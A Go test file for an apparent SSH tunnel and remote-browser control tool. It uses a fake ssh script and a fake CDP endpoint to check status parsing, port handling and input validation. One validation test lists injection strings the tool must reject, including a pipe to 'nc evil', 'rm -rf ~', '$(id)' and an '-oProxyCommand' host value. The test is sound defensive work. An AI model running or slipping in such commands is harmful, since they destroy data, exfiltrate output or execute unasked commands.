package main

import (
	"context"
	"fmt"
	"net"
	"net/http"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"

	"rbvcontrol/internal/rbv"
)

// fakeServer is an ssh stand-in: the remote command (its last argument) is answered from files in dir.
func fakeServer(t *testing.T) (dir, ssh string) {
	t.Helper()
	if runtime.GOOS == "windows" {
		t.Skip("shell script")
	}
	dir = t.TempDir()
	script := `#!/bin/sh
D="` + dir + `"
for a; do last="$a"; done
echo "$last" >> "$D/remote.log"
case "$last" in
  *"tunnel status --json"*) cat "$D/status.json"; exit $(cat "$D/status.code" 2>/dev/null || echo 0);;
  *"tunnel down"*) echo "released port 9222 (ended sshd 4242)"; exit 0;;
  *) echo "ran: $last";;
esac
`
	ssh = filepath.Join(dir, "ssh")
	if err := os.WriteFile(ssh, []byte(script), 0o755); err != nil {
		t.Fatal(err)
	}
	return dir, ssh
}

// fakeBrowser answers CDP's /json/version and /json/list on a free loopback port and returns the port.
func fakeBrowser(t *testing.T) int {
	t.Helper()
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	mux := http.NewServeMux()
	mux.HandleFunc("/json/version", func(w http.ResponseWriter, r *http.Request) {
		fmt.Fprint(w, `{"Browser":"Edg/156.0","Protocol-Version":"1.3"}`)
	})
	mux.HandleFunc("/json/list", func(w http.ResponseWriter, r *http.Request) {
		fmt.Fprint(w, `[{"id":"A","type":"page","title":"Home","url":"https://example.com/","webSocketDebuggerUrl":"ws://127.0.0.1/devtools/page/A"}]`)
	})
	srv := &http.Server{Handler: mux}
	go srv.Serve(ln)
	t.Cleanup(func() { srv.Close() })
	return ln.Addr().(*net.TCPAddr).Port
}

func freePort(t *testing.T) int {
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	p := ln.Addr().(*net.TCPAddr).Port
	ln.Close()
	return p
}

func newTestService(t *testing.T, ssh string, localPort int) *CDPService {
	t.Helper()
	s, err := NewCDPService(filepath.Join(t.TempDir(), "config.json"))
	if err != nil {
		t.Fatal(err)
	}
	c := rbv.DefaultConnSettings()
	c.SSHPath, c.LocalPort, c.AutoConnect = ssh, localPort, false
	c.Host = "alice@192.0.2.10"
	if _, err := s.SaveConnSettings(c); err != nil {
		t.Fatal(err)
	}
	return s
}

func serverSays(t *testing.T, dir, json string, code int) {
	_ = os.WriteFile(filepath.Join(dir, "status.json"), []byte(json+"\n"), 0o644)
	_ = os.WriteFile(filepath.Join(dir, "status.code"), []byte(fmt.Sprint(code)), 0o644)
	_ = os.Remove(filepath.Join(dir, "remote.log"))
}

func remoteLog(dir string) string {
	b, _ := os.ReadFile(filepath.Join(dir, "remote.log"))
	return string(b)
}

func TestCheckServerReadsRbvStatus(t *testing.T) {
	dir, ssh := fakeServer(t)
	s := newTestService(t, ssh, freePort(t))
	serverSays(t, dir, `{"port":9222,"state":"UP","owner":{"pid":7,"ageSecs":30,"title":"sshd: alice","interactive":false},"browser":"Edg/156.0"}`, 0)
	chk := s.CheckServer()
	if chk.State != "UP" || chk.Owner == nil || chk.Owner.PID != 7 || !strings.Contains(chk.Detail, "The agent can see") {
		t.Fatalf("UP not read: %+v", chk)
	}
	if !strings.Contains(remoteLog(dir), "RBV_PORT=9222 ~/.local/bin/rbv tunnel status --json") {
		t.Fatalf("wrong remote command: %s", remoteLog(dir))
	}
	serverSays(t, dir, `alice@192.0.2.10: Permission denied (publickey).`, 255)
	if chk := s.CheckServer(); chk.State != "UNREACHABLE" || !strings.Contains(chk.Detail, "refused this laptop's SSH key") {
		t.Fatalf("auth failure not explained: %+v", chk)
	}
	serverSays(t, dir, `bash: rbv: command not found`, 127)
	if chk := s.CheckServer(); chk.State != "ERROR" || !strings.Contains(chk.Detail, "Is rbv at") {
		t.Fatalf("missing rbv not explained: %+v", chk)
	}
}

func TestBusyPortDecisions(t *testing.T) {
	dir, ssh := fakeServer(t)
	ctx := context.Background()
	up := fakeBrowser(t)

	s := newTestService(t, ssh, up) // the RBV Browser answers here
	serverSays(t, dir, `{"port":9222,"state":"UP","owner":{"pid":7,"title":"sshd: alice@pts/3","interactive":true},"browser":"Edg/156"}`, 0)
	if v := s.decideBusy(ctx); v != rbv.BusyCovered {
		t.Errorf("a session that reaches a browser should count as covered, got %v", v)
	}

	serverSays(t, dir, `{"port":9222,"state":"NO_BROWSER","owner":{"pid":8,"title":"sshd: alice","interactive":false}}`, 5)
	if v := s.decideBusy(ctx); v != rbv.BusyHealed || !strings.Contains(remoteLog(dir), "tunnel down") {
		t.Errorf("a stale forward-only session should be released, got %v (%s)", v, remoteLog(dir))
	}

	serverSays(t, dir, `{"port":9222,"state":"NO_BROWSER","owner":{"pid":9,"title":"sshd: alice@pts/4","interactive":true}}`, 5)
	if v := s.decideBusy(ctx); v != rbv.BusyRetry || strings.Contains(remoteLog(dir), "tunnel down") {
		t.Errorf("an interactive terminal must never be released, got %v", v)
	}

	closed := newTestService(t, ssh, freePort(t)) // no RBV Browser on this laptop
	serverSays(t, dir, `{"port":9222,"state":"NO_BROWSER","owner":{"pid":8,"title":"sshd: alice","interactive":false}}`, 5)
	if v := closed.decideBusy(ctx); v != rbv.BusyRetry || strings.Contains(remoteLog(dir), "tunnel down") {
		t.Errorf("with the browser closed here, NO_BROWSER is expected, not stale; got %v", v)
	}

	c := s.GetConnSettings()
	c.AutoHeal = false
	_, _ = s.SaveConnSettings(c)
	serverSays(t, dir, `{"port":9222,"state":"NO_BROWSER","owner":{"pid":8,"title":"sshd: alice","interactive":false}}`, 5)
	if v := s.decideBusy(ctx); v != rbv.BusyRetry || strings.Contains(remoteLog(dir), "tunnel down") {
		t.Errorf("Auto-heal off must not release, got %v", v)
	}
}

func TestRunRBVOnlySendsPlainArguments(t *testing.T) {
	dir, ssh := fakeServer(t)
	s := newTestService(t, ssh, freePort(t))
	for _, bad := range []string{"tunnel status; reboot", "eval \"x\"", "shot | nc evil 1", "status && rm -rf ~", "$(id)", "`id`", "a > /etc/x"} {
		if _, err := s.RunRBV(bad); err == nil {
			t.Errorf("accepted %q", bad)
		}
	}
	r, err := s.RunRBV("rbv tunnel status")
	if err != nil || r.Code != 0 || !strings.Contains(r.Output, "RBV_PORT=9222 ~/.local/bin/rbv tunnel status") {
		t.Fatalf("plain command failed: %+v %v", r, err)
	}
	_ = dir
}

func TestSettingsAndOverview(t *testing.T) {
	_, ssh := fakeServer(t)
	port := fakeBrowser(t)
	s := newTestService(t, ssh, port)
	bad := s.GetConnSettings()
	bad.Host = "-oProxyCommand=calc"
	if _, err := s.SaveConnSettings(bad); err == nil {
		t.Fatal("unsafe host saved")
	}
	// Saved settings survive a reload of the config file.
	again, err := NewCDPService(s.path)
	if err != nil || again.GetConnSettings().LocalPort != port || again.GetConnSettings().SSHPath != ssh {
		t.Fatalf("settings not persisted: %+v %v", again.GetConnSettings(), err)
	}
	o := s.GetOverview()
	if !o.Browser.Running || o.Browser.Tabs != 1 || o.Verdict != "off" {
		t.Fatalf("overview with browser up, tunnel off: %+v", o)
	}
	if _, err := s.LaunchRBVBrowser(""); err != nil { // already running: only lists it
		t.Fatal(err)
	}
	if _, ok := s.cfg.Find(fmt.Sprintf("http://127.0.0.1:%d", port)); !ok {
		t.Fatal("the RBV Browser was not added to the Browsers list")
	}
}

func TestLogKeepsOrderAndLimit(t *testing.T) {
	var b logBook
	for i := 0; i < logKeep+50; i++ {
		b.add("info", "app", fmt.Sprint(i))
	}
	all := b.since(0)
	if len(all) != logKeep || all[0].Text != "50" {
		t.Fatalf("kept %d, first %q", len(all), all[0].Text)
	}
	if got := b.since(all[len(all)-3].Seq); len(got) != 2 {
		t.Fatalf("since returned %d", len(got))
	}
}
